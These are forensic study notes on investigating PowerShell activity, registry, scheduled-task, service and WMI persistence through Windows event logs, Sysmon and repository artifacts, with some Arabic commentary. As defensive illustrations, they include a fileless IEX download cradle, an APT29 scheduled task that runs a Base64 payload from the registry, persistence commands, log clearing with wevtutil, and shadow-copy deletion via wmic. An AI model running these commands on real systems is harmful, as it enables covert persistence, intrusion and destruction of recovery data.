PowerShell is an object-oriented command-line shell and scripting language developed by Microsoft for system administration and task automation. Built on the .NET framework, it uses **cmdlets** adhering to a standard `Verb-Noun` syntax (e.g., `Get-Process`, `Invoke-WebRequest`).

### Why Attackers Rely on PowerShell (LOTL)

PowerShell is a primary tool for **Living Off The Land (LOTL)**:

- **Pre-installed & Trusted**: Present on modern Windows systems, digitally signed by Microsoft, and typically trusted by application whitelisting and traditional antivirus.
- **Fileless Execution**: Supports running scripts and payloads directly in system memory (RAM) via **download cradles**, avoiding writing executable files to disk.
- **Full-Spectrum Utility**: Used across multiple stages of an intrusion:
    - _Execution_: Executing scripts, decoded Base64 strings, or staged shellcode.
    - _Discovery / Enumeration_: Gathering domain, user, network, and system information.
    - _Persistence_: Registering WMI event subscriptions, scheduled tasks, and registry run keys.
    - _Lateral Movement_: Using PowerShell Remoting via WinRM (`Enter-PSSession`, `Invoke-Command`).

---

## 2. PowerShell Event Logging Mechanisms

To investigate PowerShell attacks, Windows provides auditing across two event log channels.

```
                  [ POWERSHELL LOG CHANNELS ]
                               │
       ┌───────────────────────┴───────────────────────┐
       ▼                                                                                    ▼
[ Windows PowerShell.evtx ]                      [ Microsoft-Windows-PowerShell/Operational.evtx ]
- Classic Console Channel                         - Modern Operational Channel
- Event ID 800: Pipeline Execution            - Event ID 4104: Script Block Logging (Deobfuscated code)
  (Captures console commands)               - Event ID 4103: Module Logging (Cmdlets & Parameters)
```

---

### **A. Event ID 4104 (Script Block Logging) — The SOC Analyst's Best Friend**

- **Log Location**: `Microsoft-Windows-PowerShell/Operational.evtx`
- **Definition**: Captures the complete, **deobfuscated** content of script blocks as they are compiled and executed in memory.

#### The Underlying Mechanism

Attackers often pass heavily obfuscated or Base64-encoded commands at the command line (which is all you see in `Event ID 4688`). However, the PowerShell engine must decode and deobfuscate the code in memory to execute it. **Script Block Logging captures code at execution time after deobfuscation has already taken place.**

#### Automatic Fallback Logging

- If an administrator enables Script Block Logging in Group Policy, **all** script block executions are recorded.
- Even if Script Block Logging is **disabled**, PowerShell has a built-in safety net: it automatically evaluates code signatures and heuristics. If a script appears suspicious or uses known attack signatures, PowerShell logs **Event ID 4104 with Level: Warning** automatically.

#### Reconstructing Large, Segmented Script Blocks

If a script exceeds the maximum message length of a single event log entry, Windows splits the code across multiple consecutive `4104` events:

- **`ScriptBlock ID`**: A unique GUID assigned to the entire script execution. Every chunk belonging to the same script shares this exact same ID.
- **`Creating Scriptblock text (X of Y)`**: Indicates the segment number (`X`) out of the total count (`Y`).
- _Investigation Rule_: To assemble the full malicious script, filter by `ScriptBlock ID`, sort by event record ID or timestamp, and concatenate the code blocks from `1 of Y` to `Y of Y`.

---

### **B. Event ID 4103 (Module Logging)**

- **Log Location**: `Microsoft-Windows-PowerShell/Operational.evtx`
- **Definition**: Records pipeline execution details, bound parameters, and specific invoked cmdlets and modules.
- **Value**: Useful for identifying specific switches, parameters, and variable values passed to built-in or imported modules during command execution.

---

### **C. Event ID 800 (Pipeline Execution / Console Logging)**

- **Log Location**: `Windows PowerShell.evtx`
- **Definition**: The legacy log channel that records command lines, scripts, and pipeline executions initiated via the interactive console or PowerShell engine.
- **Value**: Enabled by default across all versions of Windows PowerShell without requiring custom Group Policy configuration.

---

## 3. Important Distinctions: Event 800 vs. 4103 vs. 4104

|Feature|Event ID 800|Event ID 4103|Event ID 4104|
|:--|:--|:--|:--|
|**Log Channel**|`Windows PowerShell.evtx`|`Microsoft-Windows-PowerShell/Operational.evtx`|`Microsoft-Windows-PowerShell/Operational.evtx`|
|**Log Focus**|Console pipeline execution|Cmdlet and module parameter binding|Raw, compiled script blocks|
|**Obfuscation State**|Often logs obfuscated command line|Parameter values|**Deobfuscated / Plaintext code**|
|**Default State**|Enabled by default|Disabled by default (GPO required)|Heuristic warnings enabled by default|

> **Remember This**: `Event ID 4688` tells you _that_ PowerShell ran and shows outer flags (e.g., `-enc`). `Event ID 4104` reveals _what_ the script actually did inside memory in plain text.

---

## 4. Supplementary PowerShell Artifacts (Non-Event Logs)

### **A. PSReadLine Command History (`ConsoleHost_history.txt`)**

- **Path**: `C:\Users\<USERNAME>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`
- **Definition**: A plaintext file maintained by the `PSReadLine` module recording interactive commands typed into the console.
- **Limitations**:
    - Only records commands executed in **interactive console sessions**.
    - Does **not** capture scripts launched non-interactively (e.g., `powershell.exe -noni -ep bypass -file script.ps1` or commands executed via automated C2 beacons).

### **B. PowerShell Transcription**

- **Definition**: A session-level auditing feature configured via Group Policy.
- **Function**: Writes a complete, text-based log of every session into a designated folder. It records invocation timestamps, user context, host metadata, input commands, and the **resulting console outputs and error messages**.

---

## 5. Investigating Suspicious PowerShell Execution

### **A. Dangerous Switches & Execution Policy Bypasses**

Attackers commonly chain specific switches to suppress visual windows and bypass local execution controls:

- `-ExecutionPolicy Bypass` (`-ep bypass`) or `-ep Unrestricted`: Bypasses client execution policies.
- `-WindowStyle Hidden` (`-w hidden`): Hides the console window from the logged-in user.
- `-NoProfile` (`-nop`): Prevents loading user profile scripts (`Microsoft.PowerShell_profile.ps1`), speeding up execution and avoiding conflicts.
- `-NonInteractive` (`-noni`): Suppresses interactive prompts that could stall unattended script execution.
- `-EncodedCommand` (`-enc`): Accepts Base64-encoded Unicode command strings to bypass basic keyword detection.

> **Key Misconception: Execution Policy is NOT a Security Boundary**
> PowerShell's Execution Policy (e.g., `Restricted`, `RemoteSigned`) is designed to prevent administrators from unintentionally running unsigned scripts. It is not an enforcement sandbox. Attackers can bypass it trivially using the `-ep bypass` command-line switch or by piping script content directly into standard input (`Get-Content script.ps1 | powershell.exe -`).

---

### **B. Fileless Download Cradles**

A download cradle downloads a remote script directly into volatile memory and executes it immediately without saving it to disk.

#### Standard Pattern:

```
IEX (New-Object System.Net.WebClient).DownloadString('[suspicious link removed]')
```

- `System.Net.WebClient`: .NET class used to make HTTP requests.
- `.DownloadString(...)`: Fetches code as an in-memory string.
- `IEX` (`Invoke-Expression`): Evaluates and executes the retrieved string immediately within the current PowerShell process.

---

## 6. APT29 Case Study (Connecting Chapters 5 & 6)

In **Chapter 5**, we tracked this process execution chain: \[\text{cod.3aka3.scr } (0\text{x214c}) \longrightarrow \text{cmd.exe } (0\text{xad4}) \longrightarrow \text{powershell.exe } (0\text{x1738})\]

- `Event ID 4688` showed `powershell.exe` launching with:

    ```
    powershell.exe -noni -ep bypass "$_=...;[System.Convert]::FromBase64String(...)"
    ```

- `Event ID 4689` confirmed that process `0x1738` exited after only **~8–11 seconds**.

### Revealing the Payload in Event ID 4104

Pivoting to `Microsoft-Windows-PowerShell/Operational.evtx` during that exact timestamp revealed **Event ID 4104**. The engine recorded the deobfuscated payload:

1. It converted the embedded Base64 string into a secondary script.
2. It created a persistent scheduled task.
3. It established an encrypted outbound C2 beacon over HTTPS.

---

## 7. Knowledge Gaps & Unanswered Questions

While the book outlines core logging and investigation workflows, keep these advanced operational nuances in mind:

- **PowerShell Version Downgrade Attacks**: Threat actors can invoke `powershell.exe -version 2`. PowerShell v2 lacks Script Block Logging and AMSI, allowing scripts to execute without generating `4104` events.
- **AMSI (Antimalware Scan Interface) Bypasses**: Adversaries often patch memory offsets in `amsi.dll` directly from their initial cradle to disable runtime memory scanning before executing main payloads.
- **Log Tampering / Clearing**: Attackers with administrative privileges may target `Microsoft-Windows-PowerShell/Operational.evtx` using `wevtutil cl` to remove forensic evidence.

---
# Chapter 7: Investigating Persistence and Lateral Movement Using Windows Event Logs

# Part 1: Investigating Persistence Techniques

Persistence is a technique used by attackers to maintain access to a compromised system across system reboots, user logoffs, or other changes that might otherwise terminate their access.

Attackers commonly abuse legitimate Windows mechanisms to establish persistence. These mechanisms include Registry Run Keys, Scheduled Tasks, Windows Services, and WMI Event Subscriptions.

The important investigation concept is that persistence is not necessarily associated with a malicious executable running continuously. Sometimes, the attacker only needs to create a mechanism that executes the payload automatically when a specific condition occurs.

---

## 1. Registry Run Keys

### Understanding Registry Run Keys

Windows provides specific Registry locations that allow applications to execute automatically during system startup or user logon.

Attackers can abuse these locations by creating a registry value that points to a malicious executable.

**Common Registry Locations:**

| Registry Path                                            | Scope                                                      |
| -------------------------------------------------------- | ---------------------------------------------------------- |
| `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`     | Executes when the specific user logs on.                   |
| `HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce` | Executes once during the next user logon.                  |
| `HKLM\Software\Microsoft\Windows\CurrentVersion\Run`     | Applies to users logging into the system.                  |
| `HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce` | Executes once according to the system-level configuration. |

**Example:**

An attacker creates a registry value:

```
Value Name: Malware
Value Data: C:\Windows\Temp\Malware.exe
```

Windows can execute the specified program automatically when the corresponding Run Key is processed.

**بمعنى أبسط:** المهاجم مش محتاج يشغّل الـMalware يدويًا كل مرة. بمجرد إضافة مساره في Registry، Windows ممكن يشغّله تلقائيًا عند تسجيل الدخول أو بدء التشغيل حسب مكان التخزين.

### Registry Auditing: Event ID 4656 vs. 4657

Two important Security Events can help investigate Registry activity.

| Event ID | Event Name                          | Investigation Purpose                                               |
| -------- | ----------------------------------- | ------------------------------------------------------------------- |
| `4656`   | A handle to an object was requested | Records a process requesting access to a Registry key.              |
| `4657`   | A registry value was modified       | Records a Registry value modification and can reveal the new value. |

**Event ID 4656 — Handle Access**

This event indicates that a process requested a handle to an object, such as a Registry key.

Important fields may include:

- Object Name
- Object Type
- Process Name
- Process ID

For example, an event might show:

```
Object Type: Key
Process Name: powershell.exe
Object Name: \REGISTRY\USER\...\CurrentVersion\Run
```
!Figure 7.2 – Event ID 4656 (A handle to an object was requested.)
This indicates that PowerShell requested access to the Run Key.

However, requesting a handle does not necessarily mean that the process modified the Registry.

**Event ID 4657 — Registry Modification**

This event records changes to Registry values.

It can provide information such as:

- Object Name
- Object Value Name
- Old Value
- New Value
- Process Name

This is particularly useful because the new value may contain the exact executable path configured for persistence.

**Important Investigation Insight:**

If Event ID 4657 is unavailable, Event ID 4656 may still help identify suspicious processes accessing Registry Run Keys.

However, 4656 is supporting evidence, not confirmation that persistence was established.

**مهم:** لازم تفرق بين إن Process وصل للـRegistry Key وبين إنه غيّر قيمة داخله. الوصول مش معناه التعديل.

**Technical Note:** Registry auditing depends on the appropriate Audit Registry policy and SACL (**System Access Control List**) configuration on the relevant key. Event 4657 is not automatically generated for every Registry modification.

---

## 2. Windows Scheduled Tasks — Event ID 4698

### Understanding Scheduled Tasks

Windows Task Scheduler allows administrators and applications to automate program execution based on predefined triggers.

Common triggers include:

- System startup.
- User logon.
- Specific date and time.
- Recurring schedules.
- Specific system events.

Attackers abuse Scheduled Tasks to execute malicious commands automatically and maintain access to compromised systems.

Tasks can be created through the Task Scheduler GUI or command-line utilities such as:

``` cmd
schtasks /create /tn mysc /tr C:\Users\Public\test.exe /sc ONLOGON /ru System
```

**EX:** The preceding command was executed by the **APT3** group using the **schtasks** command-line tool to create a new scheduled task named mysc, to execute a malicious executable, **C:\Users\Public\test.exe**, every time there a user logged in **under the context of the System account**.
### Event ID 4698 — A Scheduled Task Was Created

Windows Security Event ID `4698` records the creation of a scheduled task.

**Log Location:**

```
Security.evtx
```

The event can contain an XML representation of the task configuration inside the `Task Content` field.

This XML is particularly valuable because it reveals what the task executes and under which conditions.

### Understanding the Scheduled Task XML

| XML Element          | Description          | Investigation Value                                   |
| -------------------- | -------------------- | ----------------------------------------------------- |
| `<RegistrationInfo>` | Task metadata        | Identifies task information and author.               |
| `<Triggers>`         | Execution conditions | Reveals when the task runs.                           |
| `<Exec>`             | Execution action     | Identifies the executable and command-line arguments. |
| `<Principals>`       | Security context     | Identifies the account and logon context.             |

**1. RegistrationInfo**

Contains task metadata, such as:

- Author.
- Task URI.
- Registration information.

**2. Triggers**

Defines when the task should execute.

For example:

```
<ScheduleByDay>
    <DaysInterval>1</DaysInterval>
</ScheduleByDay>
```

This represents a daily schedule.

**3. Exec**

Defines the action performed by the task.

Important elements:

```
<Command>powershell.exe</Command>
<Arguments>-ExecutionPolicy Bypass ...</Arguments>
```

This is one of the most important sections during investigation because it reveals the actual command being executed.

**4. Principals**

Defines the security context under which the task runs.

For example, the task may execute under a particular user account or a privileged system account.

### APT29 Example — Fileless Registry Cradle

In the book's APT29 dataset, Event ID 4698 records the creation of:

```img-gallery
path: attachments/SCH-gal
type: horizontal
```

```
\MordorSchtask
```

Its execution configuration contains:

```
<Exec>
  <Command>C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe</Command>
  <Arguments>-NonI -W hidden -c "IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug).debug)))"</Arguments>
</Exec>
```

Let's break down the command:

|Component|Function|
|---|---|
|`-NonI`|Runs PowerShell in non-interactive mode.|
|`-W hidden`|Hides the PowerShell window.|
|`-c`|Executes the supplied command.|
|`gp`|PowerShell alias for `Get-ItemProperty`.|
|`FromBase64String`|Decodes Base64 content.|
|`UNICODE.GetString`|Converts the decoded bytes into a Unicode string.|
|`IEX`|Executes the resulting string as PowerShell code.|

**Investigation Insight:**

The scheduled task retrieves an encoded payload from a Registry property named `debug`, decodes it, and executes it directly in memory using `IEX`.

No `.ps1` file is necessarily required.

**بمعنى أبسط:** الـRegistry هنا مستخدم كمخزن للـPayload، والـScheduled Task هو وسيلة تشغيله تلقائيًا. المهاجم بيحاول يقلل الملفات اللي ممكن تظهر على القرص، وده بيخلي التحقيق في الـRegistry وPowerShell Logs مهم جدًا.

**Why Is This Technique Important?**

This example combines multiple techniques:

1. Scheduled Task persistence.
2. Registry-based payload storage.
3. Base64 encoding.
4. PowerShell execution.
5. In-memory execution.

Therefore, investigating only newly created files may not reveal the complete attack.

---

## 3. Windows Services — Event IDs 7045 & 4697

### Understanding Windows Services

Windows Services are background processes managed by the Service Control Manager (SCM).

The SCM is responsible for managing service installation, configuration, and execution.

The main process associated with service management is:

```
services.exe
```

Services can operate without an interactive user session and may run under privileged accounts such as:

```
LocalSystem
```

Attackers abuse Windows Services to establish persistence because services can be configured to start automatically during system startup; even if no user logs on to the system.

### Creating a Windows Service

An attacker may use:

```
sc.exe create TestService binpath= C:\Windows\Temp\Malware.exe start= auto
```

This creates a service configured to execute the specified binary automatically.

### Relevant Windows Events

| Event ID | Log Location  | Description                            | Screen                               |
| -------- | ------------- | -------------------------------------- | ------------------------------------ |
| `7045`   | System.evtx   | A service was installed in the system. |  |
| `4697`   | Security.evtx | A service was installed in the system. |  |

Both events can provide important information about the newly installed service.

**Important Fields:**

- Service Name
- Service File Name
- Service Account
- Service Start Type

### Understanding Service Start Types

| Value | Start Type      | Description                                 |
| ----- | --------------- | ------------------------------------------- |
| `0`   | Boot            | Loaded during system boot.                  |
| `1`   | System          | Loaded by the I/O subsystem.                |
| `2`   | Auto Start      | Starts automatically during system startup. |
| `3`   | Manual / Demand | Started when requested.                     |
| `4`   | Disabled        | Cannot be started normally.                 |

**Why Is Start Type 2 Important?**

Attackers may configure malicious services as Auto Start to ensure that their payload executes again after a system reboot.

However, an automatically starting service is not necessarily malicious. Many legitimate Windows services use this configuration.

### Example from the Book

The APT29 dataset contains a service installation performed by:

```
User: pbeesly
Service Name: javamtsup
Service File Name: C:\Windows\System32\javamtsup.exe
Service Account: LocalSystem
Service Start Type: 2
```

Several characteristics make this service suspicious:

- Unusual service name.
- Non-standard executable.
- Executable located inside `System32`.
- Automatic startup configuration.
- Execution under `LocalSystem`.

**بمعنى أبسط:** وجود Service جديدة مش دليل اختراق لوحده. لكن لما تلاقي اسم غير معتاد، وملف مش معروف، وبيشتغل بصلاحيات LocalSystem مع Auto Start، هنا لازم تحقق بشكل أعمق.

**Investigation Insight:**

Always investigate the service binary path, account, start type, creation time, and associated process activity.

Do not classify a service as malicious based on its Start Type alone.

---

## 4. WMI Persistence — Event ID 5861

### 1. Understanding WMI

Windows Management Instrumentation (WMI) is Microsoft's implementation of the WBEM standard. It provides a management infrastructure that allows administrators and applications to monitor, query, and control Windows systems locally and remotely.

WMI can be used for:

- System Information Collection.
- Internal Reconnaissance.
- Process and Service Management.
- Remote Command Execution.
- Privilege Escalation Discovery.
- Persistence.
- Lateral Movement.

**Important:** WMI is a legitimate Windows management technology. Its use alone does not indicate malicious activity.

According to SANS, WMI is attractive to attackers because it relies heavily on trusted Windows components and can leave a relatively small forensic footprint. [SANS Institute](https://www.sans.org/blog/investigating-wmi-attacks)

### WMI Architecture — Client vs. Server-Side Components

لفهم الـWMI attacks لازم تفرق بين الجهة اللي بتطلب تنفيذ العملية والجهة اللي بتنفذها.

| Component         | Role                                                             |
| ----------------- | ---------------------------------------------------------------- |
| `wmic.exe`        | Command-line client used to interact with WMI.                   |
| `Get-WmiObject`   | PowerShell cmdlet used to retrieve WMI objects.                  |
| `Get-CimInstance` | PowerShell cmdlet used to retrieve CIM/WMI instances.            |
| `WmiPrvSE.exe`    | WMI Provider Host; processes WMI requests on the system.         |
| `Scrcons.exe`     | Script host associated with ActiveScriptEventConsumer execution. |

**Understanding CIM (Common Information Model)**

Is a standard that defines how system management information is represented and organized.
- **Class:** Defines a type of object and its properties. Example: `Win32_Process` represents Windows processes.
- **Instance:** Represents an actual object belonging to a Class, containing real property values.
- **Property:** An attribute describing the object, such as `Name` or `ProcessId`.

**Example:**

```
PS C:\WINDOWS\system32> Get-CimInstance -ClassName Win32_Process

ProcessId             Name                              
---------                 ----                                     
0                System Idle Process            
4                        System                           
236               Secure System           
280                   Registry                         
1012                smss.exe                       
1460                csrss.exe                    
1564               wininit.exe                      
```

This command retrieves actual process instances from the `Win32_Process` class.

**بمعنى أبسط:** ان `Win32_Process` دي ال class ومعني الكوماند انه يعرضلي كل البروسيس اللي شغاله ف ال class دي هو instance تحت ال class.

**Understanding WmiPrvSE.exe**

`WmiPrvSE.exe` is the WMI Provider Host process.

When a WMI client requests an operation, the WMI infrastructure processes that request through the appropriate provider.

For example, a process creation request through WMI may result in:

```
wmic.exe
    |
    | WMI Request
    v
WmiPrvSE.exe
    |
    | Process Creation
    v
notepad.exe
```

The resulting process may have `WmiPrvSE.exe` as its parent.

**SOC Insight:** Unexpected child processes of `WmiPrvSE.exe` are worth investigating, particularly PowerShell, CMD, and suspicious executables. However, legitimate administrative activity can produce similar behavior. [SANS Institute](https://www.sans.org/blog/investigating-wmi-attacks)

---
### 2. Understanding WMI Persistence

Attackers can abuse WMI Event Subscriptions to establish persistence without relying on traditional mechanisms such as:

- Registry Run Keys.
- Scheduled Tasks.
- Windows Services.

WMI persistence can be particularly difficult to identify because the execution mechanism is based on WMI event subscriptions rather than a conventional executable configured to start automatically.

#### The Three Components of WMI Persistence

WMI Event Subscriptions rely on three components that work together.

##### 1. `__EventFilter` — The Trigger

Defines the condition that causes the event subscription to activate.

It uses WQL (WMI Query Language) to describe the condition.

**Example from the Book:**

A WQL query monitors:

```SQL
SELECT * FROM __InstanceModificationEvent WITHIN 60 
WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' 
AND TargetInstance.SystemUpTime >= 240 
AND TargetInstance.SystemUpTime <= 325
```

- The **Win32_PerfFormattedData_PerfOS_System** formatted data class provides precalculated data from performance counters that monitor more than one instance of a component processor on the computer.

The filter is configured to trigger when system uptime falls between 240 and 325 seconds.
This means the subscription can activate when the specified uptime condition is met.

##### 2. `__EventConsumer` — The Action

Defines what happens when the filter condition is satisfied.

One example is:

```
CommandLineEventConsumer
```

This consumer can execute a command or script when the associated event occurs.

For example, it may launch:

```
powershell.exe
```

Other relevant consumer types include:

|Consumer|Purpose|
|---|---|
|`CommandLineEventConsumer`|Executes a command or executable.|
|`ActiveScriptEventConsumer`|Executes scripts such as VBScript or JScript.|
|`NTEventLogEventConsumer`|Writes events to the Windows Event Log.|

**Important:** `CommandLineEventConsumer` and `ActiveScriptEventConsumer` are particularly relevant when investigating suspicious execution.

##### 3. `__FilterToConsumerBinding` — The Connection

Connects the Event Filter to the Event Consumer.
```
instance of __FilterToConsumerBinding
{
    Filter = <reference to __EventFilter>;
    Consumer = <reference to __EventConsumer>;
};
```

Without this binding, the filter and consumer are not connected as one functioning persistence mechanism.

#### Understanding the Relationship

```
__EventFilter
     |
     | Defines WHEN
     |
     v
__FilterToConsumerBinding
     |
     | Connects both components
     |
     v
__EventConsumer
     |
     | Defines WHAT
     |
     v
Command / Script Execution
```

**Memory Aid: F-C-B**

- F — Filter: When should the action happen?
- C — Consumer: What action should happen?
- B — Binding: How are they connected? [Medium](https://medium.com/@011omarekhwat/investigating-wmi-attacks-cb01b4c9cb66)

---

### 3. How WMI Persistence Is Created

نقطة مهمة: المهاجم مش مضطر يستخدم طريقة واحدة لإنشاء الـWMI Event Subscription.

فيه ثلاث طرق أساسية :

#### A. MOF File Deployment

**MOF = Managed Object Format**

A MOF file is a text-based file used to define WMI classes and instances.

Attackers can use MOF files to define:

- `__EventFilter`
- `CommandLineEventConsumer`
- `__FilterToConsumerBinding`

The MOF file can then be compiled using:

```
mofcomp.exe
```

The compiler loads the definitions into the WMI Repository.

**Important Artifact:**

```
C:\Windows\System32\wbem\Repository\OBJECTS.DATA
```

This file is part of the WMI Repository and stores WMI-related data.

An important forensic consideration is that the original MOF file may be deleted after compilation while the registered WMI objects remain active.

يعني حذف ملف الـMOF بعد الـCompilation مش معناه إن الـPersistence اتمسحت؛ لأن الـDefinitions اتسجلت بالفعل داخل الـWMI Repository.

#### B. WMIC Deployment

`wmic.exe` is a command-line utility that can interact with WMI classes and instances.

It can be used to manage WMI Event Subscriptions, including their Filters, Consumers, and Bindings.

From a detection perspective, investigate unexpected execution of `wmic.exe`, especially when its command line references:

- `root\subscription`
- `__EventFilter`
- `CommandLineEventConsumer`
- `__FilterToConsumerBinding`

#### C. PowerShell Deployment

PowerShell can also interact with WMI through CIM interfaces.

For example, the following cmdlet is used to create or manage CIM instances:

```
New-CimInstance
```

From an investigation perspective, suspicious PowerShell activity involving the WMI subscription namespace deserves attention.

**Important:** These are different deployment methods for creating the same underlying persistence mechanism. The resulting Filter, Consumer, and Binding can exist regardless of which tool was used. [Medium](https://medium.com/@011omarekhwat/investigating-wmi-attacks-cb01b4c9cb66)

---

### 4. WMI Repository and File System Artifacts

One of the most important points in the SANS article is that WMI persistence is not necessarily completely fileless.

WMI Event Subscriptions are stored in the local WMI Repository.

#### Main Repository Location

```
C:\Windows\System32\wbem\Repository\
```

An important file is:

```
OBJECTS.DATA
```

This is a binary database and is not directly human-readable.

#### MOF File Residue

Although a MOF file may be deleted after compilation, forensic traces can sometimes remain.

SANS identifies the following location as worth examining:

```
C:\Windows\System32\wbem\AutoRecover\
```

MOF files may also be referenced in:

```
HKLM\SOFTWARE\Microsoft\Wbem\CIMOM
```

The registry may contain references to AutoRecover MOF files.

**Important:** MOF files can have arbitrary names and locations. Their absence from a known directory does not rule out WMI persistence.

#### Why AutoRecover Matters

WMI uses AutoRecover MOF files to help restore certain WMI repository definitions if the repository is rebuilt.

Therefore, suspicious MOF files in the AutoRecover directory can provide additional evidence of persistence.

المهم هنا إن التحقيق مش لازم يقتصر على الـWMI Objects الحالية؛ لازم كمان تفكر في الـFile System والـRegistry Artifacts.

---

### 5. WMI Detection and Logging

#### A. Event ID 5861

The book uses Event ID `5861` to investigate WMI Event Subscription activity.

**Log Location:**

```
Microsoft-Windows-WMI-Activity/Operational.evtx
```

**Important Fields:**

|Field|Investigation Purpose|
|---|---|
|Namespace|Identifies the WMI namespace, commonly `root\subscription`.|
|Consumer|Identifies the registered consumer.|
|EventFilter|Identifies the associated filter.|
|CommandLineTemplate|May reveal the command executed by the consumer.|

**Example:**

```
Namespace: root\subscription
Consumer: CommandLineEventConsumer="Updater"
EventFilter: Updater
CommandLineTemplate: powershell.exe -noni -W hidden -enc ...
```

**Important Investigation Note:**

Event ID 5861 can provide evidence of WMI activity, but its availability and exact contents depend on Windows version and logging conditions.

Do not assume it captures every WMI persistence creation or always exposes all three components.

#### B. Sysmon Events 19, 20, and 21

Sysmon provides more specific telemetry for WMI Event Subscriptions.

| Sysmon Event ID | Description                       | Investigation Purpose                               |
| --------------- | --------------------------------- | --------------------------------------------------- |
| 19              | WmiEventFilter activity           | Identifies WMI Event Filter registration.           |
| 20              | WmiEventConsumer activity         | Identifies WMI Event Consumer registration.         |
| 21              | WmiEventConsumerToFilter activity | Identifies the binding between Filter and Consumer. |

Together, these events can help reconstruct the creation of a WMI Event Subscription.

**Example:**

```
Sysmon Event 19
      |
      v
Event Filter Registered
      |
      v
Sysmon Event 20
      |
      v
Event Consumer Registered
      |
      v
Sysmon Event 21
      |
      v
Filter and Consumer Bound
```

**Important:** Sysmon must be installed and configured to collect these events. Their absence does not prove that no WMI persistence exists.

#### C. Windows Security Event ID 4688

Event ID `4688` records process creation when the appropriate auditing is enabled.

Investigate execution of:

- `wmic.exe`
- `mofcomp.exe`
- `powershell.exe`

Pay attention to command-line arguments that reference WMI namespaces, classes, or suspicious scripts.

Command-line auditing is particularly valuable because the executable name alone may not explain what the process was doing. [Medium](https://medium.com/@011omarekhwat/investigating-wmi-attacks-cb01b4c9cb66)

---

### 6. Investigating Suspicious WMI Processes

SANS highlights process analysis as an important detection technique.

#### WmiPrvSE.exe Child Processes

Investigate unexpected processes spawned by:

```
WmiPrvSE.exe
```

Potentially suspicious children include:

| Process          | Why Investigate?                                     |
| ---------------- | ---------------------------------------------------- |
| `powershell.exe` | May indicate script execution through WMI.           |
| `cmd.exe`        | May indicate command execution through WMI.          |
| `vssadmin.exe`   | May indicate Shadow Copy manipulation.               |
| `scrcons.exe`    | Associated with ActiveScriptEventConsumer execution. |

#### Scrcons.exe (**WMI Standard Event Consumer Scripting Component**)

`Scrcons.exe` is particularly interesting because it acts as a script host for WMI ActiveScriptEventConsumer activity.

It can be associated with VBScript or JScript execution.

**Important Distinction:**

- `CommandLineEventConsumer` executes commands.
- `ActiveScriptEventConsumer` executes scripts.

Therefore, an unexpected `scrcons.exe` process deserves investigation, especially when its execution is correlated with suspicious WMI subscriptions.

#### WMI and PowerShell Remoting

Don't confuse:

```
WmiPrvSE.exe
```

with:

```
wsmprovhost.exe
```

|Process|Associated Technology|
|---|---|
|`WmiPrvSE.exe`|WMI Provider Host|
|`wsmprovhost.exe`|PowerShell Remoting / WinRM|

The SANS article specifically identifies `wsmprovhost.exe` as a process associated with PowerShell Remoting on the target machine. [SANS Institute](https://www.sans.org/blog/investigating-wmi-attacks)

---
### 7. Investigating Existing WMI Event Subscriptions

A useful detection technique is to inspect the WMI Repository directly.

The following are read-only PowerShell commands.

#### 1. Enumerate Event Filters

```
Get-CimInstance -Namespace root/subscription -ClassName __EventFilter
```

Investigate:

- Filter Name.
- Event Namespace.
- Query Language.
- WQL Query.
- CreatorSID, when available.

#### 2. Enumerate Event Consumers

```
Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer

Get-CimInstance -Namespace root/subscription -ClassName ActiveScriptEventConsumer
```

Focus on:

- Executable paths.
- CommandLineTemplate.
- Script content.
- Suspicious PowerShell arguments.
- Unusual file locations.
- Unexpected consumer names.

**Why focus on Consumers?**

Because the Consumer defines what will actually execute when the associated event occurs.

#### 3. Enumerate Filter-to-Consumer Bindings

```
Get-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding |
Select-Object Filter, Consumer
```

This helps identify which Filter is associated with which Consumer.

**Important:** Don't classify every WMI subscription as malicious. Windows and legitimate applications can create their own subscriptions.

For example, the second article shows a legitimate-looking subscription named `SCM Event Log Filter`, associated with an `NTEventLogEventConsumer`.

Attackers may also use misleading names to blend in, so names alone are insufficient evidence. [Medium](https://medium.com/@011omarekhwat/investigating-wmi-attacks-cb01b4c9cb66)

---

### 8. Offline WMI Repository Investigation

Sometimes the suspicious WMI objects cannot be adequately investigated through normal live-system queries.

In these cases, forensic analysis of the WMI Repository may provide additional evidence.

The Medium article discusses:

- Acquiring the WBEM directory using KAPE.
- Extracting `OBJECTS.DATA`.
- Analyzing the repository using WMI forensic utilities.
- Looking for suspicious WMI persistence definitions.

One referenced tool is:

[WMI_Forensics GitHub Repository](https://github.com/davidpany/WMI_Forensics?utm_source=chatgpt.com)

**Important:** Offline repository analysis is a forensic investigation technique. It complements live WMI enumeration and event-log analysis; it does not replace them. [Medium](https://medium.com/@011omarekhwat/investigating-wmi-attacks-cb01b4c9cb66)

---

### 9. Additional WMI Abuse Beyond Persistence

WMI is not limited to Persistence. Attackers can also abuse it during Post-Exploitation for reconnaissance, privilege escalation discovery, remote execution, lateral movement, and other activities.

| Activity                                              | How WMI Can Be Abused                                                                             | Example                                                                                                                                    |
| ----------------------------------------------------- | ------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------ |
| Internal Reconnaissance                               | Collecting information about users, groups, processes, installed software, and security products. | Querying running processes using `Get-CimInstance Win32_Process` or listing local user accounts using `Get-CimInstance Win32_UserAccount`. |
| Privilege Escalation Discovery                        | Discovering misconfigured services and other potential privilege escalation opportunities.        | Enumerating services and their executable paths using `Get-CimInstance Win32_Service \| Select-Object Name, StartName, PathName`.          |
| Remote Execution                                      | Executing processes on remote systems through WMI.                                                | Using `Invoke-CimMethod` with the `Win32_Process` class to create a process on a remote machine.                                           |
| Lateral Movement                                      | Using remote WMI operations to execute commands on another machine and move between systems.      | `wmic /node:192.168.1.10 process call create "cmd.exe /c whoami"`                                                                          |
| Shadow Copy Manipulation                              | Managing or deleting Volume Shadow Copies, potentially disrupting recovery mechanisms.            | `wmic shadowcopy delete /nointeractive`                                                                                                    |
